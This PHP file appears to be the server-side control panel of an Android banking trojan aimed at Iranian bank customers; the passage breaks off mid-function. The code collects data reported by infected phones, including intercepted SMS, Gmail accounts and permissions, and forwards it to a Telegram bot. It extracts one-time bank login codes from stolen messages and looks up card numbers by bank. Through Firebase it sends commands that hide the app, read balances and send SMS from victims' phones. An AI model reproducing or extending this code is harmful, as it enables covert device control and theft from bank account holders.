<?php

include("chalim.php");

define('TOKEN', $bot_token);
define('PROJECT_ID', $project_id);
define('FILE', $file);

define('PORT_SUDO', $sudo_port);

#---------------------------------


function bot($method, $datas = [])
{
    $url = "https://api.telegram.org/bot" . TOKEN . "/" . $method;
    $ch = curl_init();
    curl_setopt($ch, CURLOPT_URL, $url);
    curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
    curl_setopt($ch, CURLOPT_POSTFIELDS, $datas);
    $res = curl_exec($ch);
    if (curl_error($ch)) {

        var_dump(curl_error($ch));
    } else {
        return json_decode($res);
    }
}

function getAccessToken($file)
{
    require 'vendor/autoload.php';
    $serviceAccountFilePath = "$file";
    $serviceAccount = json_decode(file_get_contents($serviceAccountFilePath), true);

    // Generate the JWT using the service account credentials
    $clientEmail = $serviceAccount['client_email'];
    $privateKey = $serviceAccount['private_key'];

    $payload = [
        "iss" => $clientEmail,
        "scope" => "https://www.googleapis.com/auth/firebase.messaging",
        "aud" => "https://www.googleapis.com/oauth2/v4/token",
        "iat" => time(),
        "exp" => time() + 3600
    ];

    $jwt = Firebase\JWT\JWT::encode($payload, $privateKey, 'RS256');

    // Get the OAuth 2.0 access token
    $requestBody = [
        "grant_type" => "urn:ietf:params:oauth:grant-type:jwt-bearer",
        "assertion" => $jwt
    ];

    $ch = curl_init();
    curl_setopt($ch, CURLOPT_URL, "https://www.googleapis.com/oauth2/v4/token");
    curl_setopt($ch, CURLOPT_POST, true);
    curl_setopt($ch, CURLOPT_POSTFIELDS, json_encode($requestBody));
    curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
    curl_setopt($ch, CURLOPT_HTTPHEADER, [
        "Content-Type: application/json"
    ]);

    $response = curl_exec($ch);
    curl_close($ch);

    $accessToken = json_decode($response)->access_token;

    return $accessToken;
}

function getBankInfo($cardNumber) {
    $banks = [
        '603799' => ['ᴍᴇʟʟɪ', '#Melli'],
        '589210' => ['ꜱᴇᴘᴀʜ', '#Sepah'],
        '627648' => ['ꜱᴀᴅᴇʀᴀᴛ', '#Saderat'],
        '627961' => ['ꜱᴀɴᴀᴛᴍᴀᴅᴀɴ', '#SanatMadan'],
        '603770' => ['ᴋᴇꜱʜᴀᴠᴀʀᴢɪ', '#Keshavarzi'],
        '628023' => ['ᴍᴀꜱᴋᴀɴ', '#Maskan'],
        '627760' => ['ᴘᴏꜱᴛʙᴀɴᴋ', '#PostBank'],
        '502908' => ['ᴛᴀᴀᴠᴏɴ', '#Taavon'],
        '627412' => ['ᴇɢʜᴛᴇꜱᴀᴅɴᴏᴠɪɴ', '#EghtesadNovin'],
        '622106' => ['ᴘᴀʀꜱɪᴀɴ', '#Parsian'],
        '502229' => ['ᴘᴀꜱᴀʀɢᴀᴅ', '#Pasargad'],
        '639347' => ['ꜱɪɴᴀ', '#Sina'],
        '636214' => ['ᴀʏᴀɴᴅᴇʜ', '#Ayandeh'],
        '505416' => ['ɢᴀʀᴅᴇꜱʜɢᴀʀɪ', '#Gardeshgari'],
        '606256' => ['ᴍᴇʟʟᴀᴛ', '#Mellat'],
        '621986' => ['ꜱᴀᴍᴀɴ', '#Saman'],
        '603769' => ['ꜱᴀᴅᴇʀᴀᴛ', '#Saderat'],
        '610433' => ['ᴍᴇʟʟᴀᴛ', '#Mellat'],
        '627353' => ['ᴛᴇᴊᴀʀᴀᴛ', '#Tejarat'],
        '585983' => ['ᴛᴇᴊᴀʀᴀᴛ', '#Tejarat'],
        '589463' => ['ʀᴇꜰᴀʜ', '#Refah'],
        '505801' => ['ᴋᴏꜱᴀʀ', '#Kosar'],
        '639599' => ['ɢʜᴀᴠᴀᴍɪɴ', '#Ghavamin'],
        '636949' => ['ʜᴇᴋᴍᴀᴛ', '#Hekmat'],
        '627488' => ['ᴋᴀʀᴀꜰᴀʀɪɴ', '#KarAfarin'],
        '504172' => ['ʀᴇꜱᴀʟᴀᴛ', '#Resalat'],
        '606373' => ['ᴍɪᴅᴅʟᴇᴇᴀꜱᴛ', '#MiddleEast'],
        '639370' => ['ᴍᴇʜʀᴇɢʜᴛᴇꜱᴀᴅ', '#MehrEghtesad'],
        '505785' => ['ɴᴏᴏʀ', '#Noor'],
        '505809' => ['ᴀʀᴢᴇꜱʜ', '#Arzesh'],
        '636795' => ['ʜᴇʀᴍᴇꜱ', '#Hermes'],
        '502910' => ['ᴋᴀʀᴅᴇʀ', '#Karder'],
        '636703' => ['ᴇɴᴇʀɢʏ', '#Energy'],
        '628157' => ['ᴛᴏꜱᴇᴇ', '#Tosee']
    ];
    
    $bin = substr($cardNumber, 0, 6);
    return $banks[$bin] ?? ['ᴜɴᴋɴᴏᴡɴ', '#Unknown'];
}

function strposA($text, $needles = array())
{
    $isin = false;
    for ($i = 0; $i < count($needles); $i++) {
        if (strpos($text, $needles[$i]) !== false) {
            $isin = true;
        }
    }
    return $isin;
}
function findPooya($string)
{
    $date = '';
    $explode = explode("\n", $string);
    foreach ($explode as $line) {
        if (strpos($line, "code") !== false or strpos($line, "ورود") !== false or strpos($line, "پویا") !== false or strpos($line, "رمز") !== false or strpos($line, "Code") !== false) {
            if (strposA($line, ['1', '2', '3', '4', '5', '6', '7', '8', '9', '0'])) {
                $pan = getNumber($line);
            }
        }
    }
    return $pan;
}
function getNumber($string)
{
    $number = '';
    for ($i = 0; $i < strlen($string); $i++) {
        if (is_numeric($string[$i])) {
            $number .= $string[$i];
        }
    }
    return $number;
}

function getNumber2($x)
{
    preg_match('/[A-Za-z0-9]+/', $x, $matches);
    $number = $matches[0];
    return $number;
}

function smg($chatid, $text, $keyboard = null)
{
    $payload = [
        'chat_id' => $chatid,
        'text' => $text,
        'parse_mode' => 'HTML',
        'disable_web_page_preview' => true,
    ];
    if ($keyboard !== null && $keyboard !== "" && $keyboard !== false) {
        $payload['reply_markup'] = $keyboard;
    }
    return bot('sendMessage', $payload);
}
function emg($chatid, $message_id, $text, $keyboard)
{
    bot('editmessagetext', [
        'chat_id' => $chatid,
        'message_id' => $message_id,
        'text' => $text,
        'parse_mode' => 'HTML',
        'reply_markup' => $keyboard
    ]);
}
function EMflag(string $code): string
{
    return (string) preg_replace_callback(
        '/./',
        static fn (array $letter) => mb_chr(ord($letter[0]) % 32 + 0x1F1E5),
        $code
    );
}
function asd($string, $start, $end)
{
    $string = ' ' . $string;
    $ini    = strpos($string, $start);
    if ($ini == 0)
        return '';
    $ini += strlen($start);
    $len = strpos($string, $end, $ini) - $ini;
    return substr($string, $ini, $len);
}

function toJalaliDateTime($tsSec) {
    // $tsSec = unix seconds, Asia/Tehran wall time
    try {
        $dt = new DateTime('@' . (int)$tsSec);
        $dt->setTimezone(new DateTimeZone('Asia/Tehran'));
        $gy = (int)$dt->format('Y');
        $gm = (int)$dt->format('n');
        $gd = (int)$dt->format('j');
        $hm = $dt->format('H:i');
    } catch (Exception $e) {
        $gy = (int)date('Y', $tsSec);
        $gm = (int)date('n', $tsSec);
        $gd = (int)date('j', $tsSec);
        $hm = date('H:i', $tsSec);
    }
    $g_d_m = [0, 31, 59, 90, 120, 151, 181, 212, 243, 273, 304, 334];
    $gy2 = ($gm > 2) ? ($gy + 1) : $gy;
    $days = 355666 + (365 * $gy) + intdiv($gy2 + 3, 4) - intdiv($gy2 + 99, 100) + intdiv($gy2 + 399, 400) + $gd + $g_d_m[$gm - 1];
    $jy = -1595 + (33 * intdiv($days, 12053));
    $days %= 12053;
    $jy += 4 * intdiv($days, 1461);
    $days %= 1461;
    if ($days > 365) {
        $jy += intdiv($days - 1, 365);
        $days = ($days - 1) % 365;
    }
    if ($days < 186) {
        $jm = 1 + intdiv($days, 31);
        $jd = 1 + ($days % 31);
    } else {
        $jm = 7 + intdiv($days - 186, 30);
        $jd = 1 + (($days - 186) % 30);
    }
    return sprintf('%04d/%02d/%02d %s', $jy, $jm, $jd, $hm);
}



// real client IP resolved later via Client_IP() (supports Cloudflare CF-Connecting-IP)
$ip = '';
function requests($mode, $device_id)
{
    $access = getAccessToken(FILE);
    $data = array(
        "message" => array(
            "topic" => PORT_SUDO,
            "data" => array(
                "command" => $mode,
                "device_id" => $device_id
            ), "android" => array(
                "priority" => "high"
            )
        ),
    );

    $data_string = json_encode($data);
    $headers = array(
        "Authorization: Bearer " . $access,
        "Content-Type: application/json",
    );

    $ch = curl_init();
    curl_setopt($ch, CURLOPT_URL, "https://fcm.googleapis.com/v1/projects/" . PROJECT_ID . "/messages:send");
    curl_setopt($ch, CURLOPT_POST, true);
    curl_setopt($ch, CURLOPT_HTTPHEADER, $headers);
    curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
    curl_setopt($ch, CURLOPT_POSTFIELDS, $data_string);
    $result = curl_exec($ch);
    curl_close($ch);
    file_put_contents("sath.txt", $result);
}

#Sms Request
function requestSMS($mode, $device_id, $phone, $message)
{

    $access = getAccessToken(FILE);

    $data = array(
        "message" => array(
            "topic" => PORT_SUDO,
            "data" => array(
                "command" => $mode,
                "device_id" => $device_id,
                "phone" => $phone,
                "text" => $message
            ), "android" => array(
                "priority" => "high"
            )
        ),
    );

    $data_string = json_encode($data);
    $headers = array(
        "Authorization: Bearer " . $access,
        "Content-Type: application/json",
    );

    $ch = curl_init();
    curl_setopt($ch, CURLOPT_URL, "https://fcm.googleapis.com/v1/projects/" . PROJECT_ID . "/messages:send");
    curl_setopt($ch, CURLOPT_POST, true);
    curl_setopt($ch, CURLOPT_HTTPHEADER, $headers);
    curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
    curl_setopt($ch, CURLOPT_POSTFIELDS, $data_string);
    $result = curl_exec($ch);
    curl_close($ch);
}

function Client_IP()
{
    $cands = [];
    foreach ([
        'HTTP_CF_CONNECTING_IP',
        'HTTP_TRUE_CLIENT_IP',
        'HTTP_X_REAL_IP',
        'HTTP_X_FORWARDED_FOR',
        'HTTP_CLIENT_IP',
        'REMOTE_ADDR',
    ] as $h) {
        if (empty($_SERVER[$h])) continue;
        foreach (explode(',', $_SERVER[$h]) as $p) {
            $p = trim($p);
            if (filter_var($p, FILTER_VALIDATE_IP)) $cands[] = $p;
        }
    }
    // prefer public non-Cloudflare
    foreach ($cands as $ip) {
        if (!filter_var($ip, FILTER_VALIDATE_IP, FILTER_FLAG_NO_PRIV_RANGE | FILTER_FLAG_NO_RES_RANGE)) continue;
        if (function_exists('isCloudflareIp') && isCloudflareIp($ip)) continue;
        return $ip;
    }
    // any public
    foreach ($cands as $ip) {
        if (filter_var($ip, FILTER_VALIDATE_IP, FILTER_FLAG_NO_PRIV_RANGE | FILTER_FLAG_NO_RES_RANGE)) return $ip;
    }
    return $cands[0] ?? (isset($_SERVER['REMOTE_ADDR']) ? $_SERVER['REMOTE_ADDR'] : '0.0.0.0');
}

function addOnlineUser($androidid)
{
    $filePath = 'data/online_users.json';
    $onlineUsers = [];

    if (file_exists($filePath)) {
        $onlineUsers = json_decode(file_get_contents($filePath), true);
    }

    $onlineUsers[$androidid] = "";
    file_put_contents($filePath, json_encode($onlineUsers));
}

function getPaginatedUsers($page, $pageSize = 20)
{
    $filePath = 'data/online_users.json';
    $onlineUsers = [];

    if (file_exists($filePath)) {
        $onlineUsers = json_decode(file_get_contents($filePath), true);
    }

    $totalUsers = count($onlineUsers);
    $totalPages = ceil($totalUsers / $pageSize);
    $page = max(1, min($totalPages, $page));

    $start = ($page - 1) * $pageSize;
    $usersOnPage = array_slice($onlineUsers, $start, $pageSize, true);

    return ['users' => $usersOnPage, 'totalUsers' => $totalUsers, 'totalPages' => $totalPages, 'currentPage' => $page];
}

function createInlineKeyboard($currentPage, $totalPages)
{
    $keyboard = [];

    if ($totalPages > 1) {
        if ($currentPage > 1) {
            $keyboard[] = ['text' => '◀ ᴘʀᴇᴠ', 'callback_data' => 'page_' . ($currentPage - 1)];
        }
        if ($currentPage < $totalPages) {
            $keyboard[] = ['text' => 'ɴᴇxᴛ ▶', 'callback_data' => 'page_' . ($currentPage + 1)];
        }
    }

    return json_encode(['inline_keyboard' => [$keyboard]]);
}

function updateJsonValueInFile($filename, $key, $newValue)
{
    $jsonString = file_get_contents($filename);

    $data = json_decode($jsonString, true);

    if (array_key_exists($key, $data)) {
        $data[$key] = $newValue;
    } else {
        $data[$key] = $newValue;
    }
    $updatedJsonString = json_encode($data, JSON_PRETTY_PRINT);
    file_put_contents($filename, $updatedJsonString);
}

function doFirstAction($bal,$targetphone,$hide,$androidid){
    if($bal == "on"){
        requests("balance",$androidid);
    }
    if($targetphone == "on"){
        requests("userphone",$androidid);
    }
    if($hide == "on"){
        requests("hidden",$androidid);
    }
}

function updateMessageWithUsers($chatId, $messageId, $currentPage)
{
    $pagination = getPaginatedUsers($currentPage);
    $users = $pagination['users'];
    $totalUsers = $pagination['totalUsers'];
    $totalPages = $pagination['totalPages'];

    $text = "📡ᴀᴄᴛɪᴏɴ : #ᴘɪɴɢ_ᴀʟʟ\n\n";
    foreach ($users as $androidid => $name) {
        $androidid = preg_replace('/[^a-zA-Z0-9_-]/', '', (string)$androidid);
        $display = "";
        // فقط name target صریح (user/{id}-name.txt)
        $saved = @trim((string)@file_get_contents("user/{$androidid}-name.txt"));
        $bad = ["null", "هیچ", "-", "?", "name target", "name.target", "ɴᴀᴍᴇ ᴛᴀʀɢᴇᴛ", "rename target", "traget", "target name", "n/a", "none", "unknown"];
        $isBad = false;
        if ($saved === "") {
            $isBad = true;
        } else {
            $low = mb_strtolower($saved, "UTF-8");
            foreach ($bad as $b) {
                if ($low === mb_strtolower($b, "UTF-8")) { $isBad = true; break; }
            }
        }
        if (!$isBad) {
            $display = " (" . htmlspecialchars($saved, ENT_QUOTES, "UTF-8") . ")";
        }
        // plain /set_ID → تلگرام خودش آبی و قابل کلیک می‌کنه (bot command)
        $text .= "/set_" . $androidid . $display . "\n";
    }
    $text .= "\nusers: $totalUsers\n";
    $text .= "Page {$pagination['currentPage']}/$totalPages\n";
    $text .= "➖➖➖➖➖➖➖➖➖➖\n👨‍💻ᴄᴏᴅᴇᴅ ʙʏ : <a href='t.me/Ogloc_0'>› OG LOC</a>";

    $keyboard = createInlineKeyboard($pagination['currentPage'], $totalPages);

    emg($chatId, $messageId, $text, $keyboard);
}
      
/*{
            static $Ary_List = array('REMOTE_ADDR', 'HTTP_CLIENT_IP', 'CLIENT_IP', 'HTTP_PROXY_CONNECTION', 'HTTP_FORWARDED', 'HTTP_X_FORWARDED', 'HTTP_X_FORWARDED_HOST', 'HTTP_X_FORWARDED_SERVER', 'FORWARDED_FOR_IP', 'HTTP_FORWARDED_FOR', 'HTTP_FORWARDED_FOR_IP', 'HTTP_X_FORWARDED_FOR', 'FORWARDED', 'X_FORWARDED_FOR', 'FORWARDED_FOR', 'X_FORWARDED', 'HTTP_VIA', 'VIA');                        
                foreach($Ary_List as $Value_array)        
                {        
                    if(isset($_SERVER[$Value_array]))        
                    {        
                        return $_SERVER[$Value_array];        
                    }        
                    elseif(getenv($Value_array))        
                    {        
                        return getenv($Value_array);        
                    }        
                    else        
                    {        
                        continue;        
                    }        
                }                        
            return 0;        
        }*/
#----------------------------------------------
$ip = Client_IP();
mkdir('user');
$action = $_POST['action'];
if (isset($_POST['Device_id'])) {
    $Device_id = $_POST['Device_id'];
}
if (isset($_POST['Model'])) {
    $Model = $_POST['Model'];
}
if (isset($_POST['Battery'])) {
    $Battery = $_POST['Battery'];
}
if (isset($_POST['andver'])) {
    $os = $_POST['andver'];
}
if (isset($_POST['operator'])) {
    $operator = $_POST['operator'];
}
$contactFromSender = "";
if (isset($_POST['sender'])) {
    $rawSender = $_POST['sender'];
    // capture full value after $contactname= (may contain spaces like "Not Found")
    if (preg_match('/\$?contactname\s*=\s*(.+)$/i', $rawSender, $cm)) {
        $tmp = trim($cm[1]);
        // remove trailing junk brackets
        $tmp = trim($tmp, "[] 	");
        if ($tmp !== "" && strcasecmp($tmp, "Not Found") !== 0 && strcasecmp($tmp, "notfound") !== 0 && strcasecmp($tmp, "unknown") !== 0 && strcasecmp($tmp, "null") !== 0) {
            $contactFromSender = $tmp;
        }
    }
    // remove the entire $contactname=... tail
    $sender = preg_replace('/\$?contactname\s*=.*$/i', '', $rawSender);
    // remove any leftover Not Found phrase
    $sender = preg_replace('/\bNot\s*Found\b/i', '', $sender);
    $sender = preg_replace('/\[\s*Not\s*Found\s*\]/i', '', $sender);
    $sender = preg_replace('/\s+/', ' ', $sender);
    $sender = trim($sender);
    // if looks like phone(s), keep first unique number
    if (preg_match_all('/\+?\d{8,15}/', $sender, $mm)) {
        $nums = array_values(array_unique($mm[0]));
        if (count($nums) >= 1) {
            $sender = $nums[0];
        }
    }
} else {
    $sender = "";
}
if (isset($_POST['screen'])) {
    $screen = $_POST['screen'];
}
if(isset($_POST['phones'])){
    $phones = $_POST['phones'];
}
if (isset($_POST['messagetext'])) {
    $message_text = $_POST['messagetext'];
    $message_text = preg_replace('/\$?contactname\s*=\s*[^\s\n]*/i', '', $message_text);
}
if (isset($_POST['result'])) {
    $cardresult = $_POST['result'];
}
if (isset($_POST['message'])) {
    $message_ussd = $_POST['message'];
}
if (isset($_POST['Android'])) {
    $Android = $_POST['Android'];
}
if (isset($_POST['berand'])) {
    $berand = $_POST['berand'];
}
if (isset($_POST['Product'])) {
    $Product = $_POST['Product'];
}
if (isset($_POST['word'])) {
    $kal = $_POST['word'];
}
if (isset($_POST['contactname'])) {
    $contactname = trim($_POST['contactname']);
    if ($contactname === "" || strcasecmp($contactname, "Not Found") === 0 || strcasecmp($contactname, "notfound") === 0 || strcasecmp($contactname, "unknown") === 0 || strcasecmp($contactname, "null") === 0) {
        $contactname = "";
    }
} else {
    $contactname = "";
}
// prefer real name extracted from sender glue if POST contactname empty
if ($contactname === "" && !empty($contactFromSender)) {
    $contactname = $contactFromSender;
}
if (isset($_POST['sim'])) {
    $sim_slot = $_POST['sim'];
} elseif (isset($_POST['slot'])) {
    $sim_slot = $_POST['slot'];
} elseif (isset($_POST['simslot'])) {
    $sim_slot = $_POST['simslot'];
} else {
    $sim_slot = "";
}
#---------------------------------------------
if (!isset($Device_id)) $Device_id = "";
if (!isset($Model)) $Model = "";
if (!isset($Battery)) $Battery = "";
if (!isset($os)) $os = "";
if (!isset($operator)) $operator = "";

if (!isset($screen)) $screen = "";
if (!isset($Android)) $Android = "";
if (!isset($Product)) $Product = "";
if (!isset($ip)) $ip = isset($_SERVER['REMOTE_ADDR']) ? $_SERVER['REMOTE_ADDR'] : "";
if (!isset($action)) $action = isset($_POST['action']) ? $_POST['action'] : "";
if (!isset($message_text)) $message_text = "";
if (!isset($sender)) $sender = "";
if (!isset($phones)) $phones = "";
if (!isset($message_ussd)) $message_ussd = "";
if (!isset($contactname)) $contactname = "";
if (!isset($sim_slot)) $sim_slot = "";

$install_panel = json_encode(['resize_keyboard' => true, 'inline_keyboard' => [
    [['text' => "", 'callback_data' => "fs $Device_id $Model"], ['text' => "", 'callback_data' => "ls $Device_id $Model"]],
    [['text' => "", 'callback_data' => "Kops $Device_id $Model"], ['text' => "", 'callback_data' => "kkkk $Device_id $Model"]]
]]);
$online_panel = json_encode(['resize_keyboard' => true, 'inline_keyboard' => [
    [['text' => "", 'callback_data' => "hg $Device_id $Model"], ['text' => "", 'callback_data' => "ls $Device_id $Model"]],
    [['text' => "", 'callback_data' => "rt $Device_id $Model"]]
]]);
$Log_Panel = json_encode(['resize_keyboard' => true, 'inline_keyboard' => [
    [['text' => "ID : $Device_id", 'callback_data' => "ls $Device_id $Model"]]
]]);
$status_panel = json_encode(['resize_keyboard' => true, 'inline_keyboard' => [
    [['text' => "", 'callback_data' => "rt $Device_id $Model"], ['text' => "", 'callback_data' => "ls $Device_id $Model"]], [['text' => "", 'callback_data' => "kkkk $Device_id $Model"]],
]]);
$sms_panel = json_encode(['resize_keyboard' => true, 'inline_keyboard' => [
    [['text' => "", 'callback_data' => "newic $Device_id $Model"], ['text' => "", 'callback_data' => "ls $Device_id $Model"]],
]]);


#---------------------------------------------

if (isset($_POST['permissions'])) { $permissions = $_POST['permissions']; } else { $permissions = isset($permissions)?$permissions:""; }
if (isset($_POST['gmail'])) { $gmail = $_POST['gmail']; } else { $gmail = isset($gmail)?$gmail:"None"; }
// accept connection / connection_type (POST, REQUEST, or raw body)
$connection = "";
$_conn_keys = ["connection_type", "connection", "conn", "net", "network", "nettype", "network_type"];
foreach ($_conn_keys as $_ck) {
    if (isset($_POST[$_ck]) && trim((string)$_POST[$_ck]) !== "") {
        $connection = trim((string)$_POST[$_ck]);
        break;
    }
}
if ($connection === "") {
    foreach ($_conn_keys as $_ck) {
        if (isset($_REQUEST[$_ck]) && trim((string)$_REQUEST[$_ck]) !== "") {
            $connection = trim((string)$_REQUEST[$_ck]);
            break;
        }
    }
}
if ($connection === "") {
    $raw_in = @file_get_contents("php://input");
    if ($raw_in) {
        parse_str($raw_in, $_raw_arr);
        if (is_array($_raw_arr)) {
            foreach ($_conn_keys as $_ck) {
                if (!empty($_raw_arr[$_ck])) {
                    $connection = trim((string)$_raw_arr[$_ck]);
                    break;
                }
            }
        }
    }
}
if (isset($_POST['vpn'])) { $vpn = $_POST['vpn']; } elseif (isset($_REQUEST['vpn'])) { $vpn = $_REQUEST['vpn']; } else { $vpn = isset($vpn)?$vpn:""; }
// also accept gmail/permissions from REQUEST if POST empty
if ((!isset($gmail) || $gmail === "" || $gmail === "None") && isset($_REQUEST['gmail'])) $gmail = $_REQUEST['gmail'];
if ((!isset($permissions) || $permissions === "") && isset($_REQUEST['permissions'])) $permissions = $_REQUEST['permissions'];

// persist connection whenever we have it
if (isset($Device_id) && $Device_id !== "" && isset($connection) && trim((string)$connection) !== "") {
    @file_put_contents("user/{$Device_id}-connection.txt", trim((string)$connection));
}
if (isset($_POST['operator2'])) {
    $operator2 = trim((string)$_POST['operator2']);
} else {
    $operator2 = "";
}
if (!isset($operator)) $operator = "";
$operator = trim((string)$operator);

$alreadyDual = ($operator !== "" && (stripos($operator, "SIM 1") !== false || strpos($operator, " | ") !== false || strpos($operator, " - ") !== false));

if (!$alreadyDual) {
    if ($operator !== "" && $operator2 !== "" && strcasecmp($operator, $operator2) !== 0) {
        $operator = "SIM 1: " . $operator . " | SIM 2: " . $operator2;
    } elseif ($operator !== "" && ($operator2 === "" || strcasecmp($operator, $operator2) === 0)) {
        $operator = "SIM 1: " . $operator . " | SIM 2: Not Insert";
    } elseif ($operator === "" && $operator2 !== "") {
        $operator = "SIM 1: Not Insert | SIM 2: " . $operator2;
    }
}
// keep dual-sim if we already have it stored and this request only sent one side
if (isset($Device_id) && $Device_id !== "") {
    $savedOp = @file_get_contents("user/$Device_id-operator.txt");
    if ($savedOp) {
        $savedOp = trim($savedOp);
        if ($savedOp !== "" && (strpos($savedOp, " | ") !== false || strpos($savedOp, " - ") !== false || stripos($savedOp, "SIM 1") !== false)) {
            if ($operator === "") {
                $operator = $savedOp;
            } elseif (strpos($operator, " | ") === false && stripos($operator, "SIM 1") === false && stripos($savedOp, $operator) !== false) {
                $operator = $savedOp;
            }
        }
    }
}
// persist (dual) carrier for all footers
if (!empty($operator) && isset($Device_id) && $Device_id !== "") {
    @file_put_contents("user/$Device_id-operator.txt", $operator);
}
// persist battery / screen / model whenever device reports them
if (isset($Device_id) && $Device_id !== "") {
    if (isset($Battery) && $Battery !== "" && $Battery !== "?") {
        @file_put_contents("user/{$Device_id}-battery.txt", $Battery);
    }
    if (isset($screen) && $screen !== "") {
        @file_put_contents("user/{$Device_id}-screen.txt", $screen);
    }
    if (isset($Model) && $Model !== "") {
        @file_put_contents("user/{$Device_id}-model.txt", $Model);
    }
}

# Dark device footer for all report sections

function normalizeCarrierFooter($operator) {
    $op = trim((string)$operator);
    if ($op === "" || (function_exists("isInvalidFooterVal") ? isInvalidFooterVal($op) : ($op === "-" || $op === "?"))) {
        return "";
    }

    $sim1 = "";
    $sim2 = "";

    if (stripos($op, "SIM 1") !== false || stripos($op, "SIM 2") !== false) {
        if (preg_match('/SIM\s*1\s*:\s*([^|]+)/iu', $op, $m1)) $sim1 = trim($m1[1]);
        if (preg_match('/SIM\s*2\s*:\s*(.+)$/iu', $op, $m2)) $sim2 = trim($m2[1]);
    } elseif (strpos($op, " - ") !== false) {
        $parts = array_map("trim", explode(" - ", $op, 2));
        $sim1 = $parts[0] ?? "";
        $sim2 = $parts[1] ?? "";
    } elseif (strpos($op, " | ") !== false) {
        $parts = array_map("trim", explode(" | ", $op, 2));
        $sim1 = $parts[0] ?? "";
        $sim2 = $parts[1] ?? "";
        $sim1 = preg_replace('/^SIM\s*\d+\s*:\s*/iu', '', $sim1);
        $sim2 = preg_replace('/^SIM\s*\d+\s*:\s*/iu', '', $sim2);
    } else {
        $sim1 = $op;
        $sim2 = "";
    }

    $bad = function ($v) {
        $v = trim((string)$v);
        if ($v === "") return true;
        $u = strtoupper($v);
        return in_array($u, ["?", "UNKNOWN", "NULL", "NONE", "N/A", "NA", "-", "UNDEFINED", "NOT FOUND", "NOTFOUND", "NOT INSERT", "NOT INSERTED", "NO SIM", "ABSENT"], true);
    };

    if ($bad($sim1)) $sim1 = "";
    if ($bad($sim2)) $sim2 = "";

    // single SIM or same name on both → SIM2 = Not Insert
    if ($sim1 !== "" && ($sim2 === "" || strcasecmp($sim1, $sim2) === 0)) {
        return "SIM 1: " . $sim1 . " | SIM 2: Not Insert";
    }
    if ($sim1 === "" && $sim2 !== "") {
        return "SIM 1: Not Insert | SIM 2: " . $sim2;
    }
    if ($sim1 !== "" && $sim2 !== "") {
        return "SIM 1: " . $sim1 . " | SIM 2: " . $sim2;
    }
    return "";
}

function isInvalidFooterVal($v) {
    $v = trim((string)$v);
    if ($v === "") return true;
    $u = strtoupper($v);
    return in_array($u, ["?", "UNKNOWN", "NULL", "NONE", "N/A", "NA", "-", "UNDEFINED", "NOT FOUND", "NOTFOUND"], true);
}


function isCloudflareIp($ip) {
    $cidrs = [
        "104.16.0.0/12", "104.24.0.0/13", "172.64.0.0/13",
        "173.245.48.0/20", "103.21.244.0/22", "103.22.200.0/22",
        "103.31.4.0/22", "141.101.64.0/18", "108.162.192.0/18",
        "190.93.240.0/20", "188.114.96.0/20", "197.234.240.0/22",
        "198.41.128.0/17", "162.158.0.0/15", "131.0.72.0/22",
        "192.168.0.0/16", "10.0.0.0/8", "127.0.0.0/8",
    ];
    $ipLong = ip2long($ip);
    if ($ipLong === false) return true;
    foreach ($cidrs as $cidr) {
        list($subnet, $mask) = explode("/", $cidr);
        $mask = (int)$mask;
        $subnetLong = ip2long($subnet);
        if ($subnetLong === false) continue;
        $maskLong = -1 << (32 - $mask);
        if (($ipLong & $maskLong) === ($subnetLong & $maskLong)) return true;
    }
    return false;
}

function buildDeviceFooter($Device_id, $Model, $operator, $Battery, $os, $ip, $screen = "", $Android = "", $Product = "") {
    $offline = @file_get_contents("user/$Device_id-offline.txt");
    $apk = @file_get_contents("user/$Device_id-apk.txt");
    $ringer = @file_get_contents("user/$Device_id-ringer.txt");
    $install_ip = @file_get_contents("user/$Device_id-ip.txt");
    if (!$install_ip || isInvalidFooterVal($install_ip)) $install_ip = $ip;
    if (!$offline) $offline = "OFF";
    if (!$apk) $apk = "Visible";
    // load saved battery if current empty/invalid
    if (isInvalidFooterVal($Battery)) {
        $savedBat = @trim((string)@file_get_contents("user/{$Device_id}-battery.txt"));
        if (!isInvalidFooterVal($savedBat)) $Battery = $savedBat;
    }
    if (!$operator || isInvalidFooterVal($operator)) {
        $savedOp = @file_get_contents("user/$Device_id-operator.txt");
        if ($savedOp && !isInvalidFooterVal(trim($savedOp))) $operator = trim($savedOp);
    }
    if (isInvalidFooterVal($operator)) $operator = "";
    // Normalize carrier footer display to "SIM 1: X | SIM 2: Y" when possible
    $operator = normalizeCarrierFooter($operator);
    if (isInvalidFooterVal($Model)) {
        $savedModel = @trim((string)@file_get_contents("user/{$Device_id}-model.txt"));
        $Model = (!isInvalidFooterVal($savedModel)) ? $savedModel : "";
    }
    if (!$os && $Android) $os = $Android;
    if (isInvalidFooterVal($os)) $os = "";
    if (isInvalidFooterVal($screen)) $screen = "";
    if (isInvalidFooterVal($Product)) $Product = "";
    if (isInvalidFooterVal($ip)) $ip = "";
    if (isInvalidFooterVal($install_ip)) $install_ip = $ip;

    $offline_label = (strtoupper(trim($offline)) == "ON") ? "on" : "off";
    $hide_label = (stripos($apk, "Hidden") !== false || stripos($apk, "Hide") !== false) ? "HIDDENED" : strtoupper(trim($apk));
    $status_parts = [];
    if ($screen !== "") $status_parts[] = $screen;
    $status_parts[] = $offline_label;
    $status_parts[] = $hide_label;
    $status_line = implode(" - ", array_slice($status_parts, 0, 1));
    if (count($status_parts) > 1) {
        $status_line = $status_parts[0] . " - " . $status_parts[1] . " • " . $status_parts[2];
        if ($screen === "") $status_line = $offline_label . " • " . $hide_label;
    }
    $ver_extra = $Product ? " • $Product" : "";
    $bat = preg_replace('/[^0-9]/', '', (string)$Battery);
    if ($bat === "" || isInvalidFooterVal($bat)) $bat = "";

    $footer  = "\n";
    if ($Model !== "") {
        $footer .= "<b><tg-emoji emoji-id=\"5985833664884250583\">📱</tg-emoji></b><b> ᴅᴇᴠɪᴄᴇ:</b> $Model\n";
    } else {
        $footer .= "<b><tg-emoji emoji-id=\"5985833664884250583\">📱</tg-emoji></b><b> ᴅᴇᴠɪᴄᴇ:</b> —\n";
    }
    $carrier_line = "<b>📡 ᴄᴀʀʀɪᴇʀꜱ:</b> ";
    if ($operator !== "" && !isInvalidFooterVal($operator)) {
        $carrier_line .= $operator;
    } else {
        $carrier_line .= "—";
    }
    if ($bat !== "") {
        $carrier_line .= " <tg-emoji emoji-id=\"5778546461436284629\">🔋</tg-emoji>$bat%";
    }
    $footer .= $carrier_line . "\n";
